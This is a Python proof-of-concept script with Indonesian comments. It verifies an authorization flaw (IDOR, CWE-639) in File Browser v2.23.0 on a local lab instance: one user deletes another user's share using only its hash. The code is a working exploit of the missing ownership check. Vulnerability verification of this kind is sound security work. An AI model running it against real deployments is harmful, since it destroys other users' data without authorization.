"""Ground truth DELETE /api/share/{hash} di File Browser v2.23.0 (dijalankan SETELAH temuan dikunci).

Membuktikan secara independen (permintaan HTTP mentah, tanpa pagar.py) bahwa pengguna A dapat
MENGHAPUS share milik pengguna B hanya dengan hash B — tanpa memiliki share itu. IDOR/BOLA,
CWE-639. Dikonfirmasi juga di sumber: v2.23.0 shareDeleteHandler memanggil Share.Delete(hash)
tanpa cek pemilik; 2.45.1 menambah `if link.UserID != d.user.ID && !Perm.Admin` (CVE-2025-64523).

Jalankan dari akar repo:  python -I bukti/filebrowser_gt.py
"""
import json, os, sys, urllib.request as U, urllib.error

sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "target-filebrowser")))
import filebrowser  # noqa: E402


def login(base, u, p):
    d = json.dumps({"username": u, "password": p, "recaptcha": ""}).encode()
    r = U.Request(base + "/api/login", data=d, headers={"Content-Type": "application/json"})
    return U.urlopen(r, timeout=10).read().decode().strip()


def call(base, m, p, tok, body=None):
    h = {"X-Auth": tok}
    if body is not None:
        h["Content-Type"] = "application/json"
        body = json.dumps(body).encode()
    r = U.Request(base + p, data=body, method=m, headers=h)
    try:
        x = U.urlopen(r, timeout=10)
        return x.status, x.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()[:200]


def main():
    with filebrowser.nyala() as base:
        A = login(base, "pauser", "Lab-pa-123456")
        B = login(base, "pbuser", "Lab-pb-123456")
        print("token A != token B:", A != B, "(dua pengguna non-admin berbeda, scope berbeda)")

        st, body = call(base, "POST", "/api/share/pagar.txt", B, {})
        hashB = json.loads(body)["hash"]
        print(f"B membuat share: {st} hash={hashB} userID={json.loads(body).get('userID')}")
        print("B lihat /api/shares   :", call(base, "GET", "/api/shares", B)[1][:120])

        st, body = call(base, "DELETE", "/api/share/" + hashB, A)
        print(f">>> A (pengguna lain) DELETE /api/share/{hashB}: {st} {body.strip()!r}")

        after = call(base, "GET", "/api/shares", B)[1]
        print("B lihat /api/shares SESUDAH:", after[:120])
        print("    -> share B masih ada?", hashB in after,
              "| KESIMPULAN:", "IDOR TERKONFIRMASI (A menghapus share B)" if hashB not in after else "aman")

        print("A hapus hash ngawur   :", call(base, "DELETE", "/api/share/tidakada123", A)[0],
              "(200 = handler hapus-by-hash tanpa cek keberadaan/pemilik)")
        st2, b2 = call(base, "POST", "/api/share/pagar.txt", B, {})
        h2 = json.loads(b2)["hash"]
        print("baseline B hapus miliknya:", call(base, "DELETE", "/api/share/" + h2, B)[0], "(sah)")


if __name__ == "__main__":
    main()
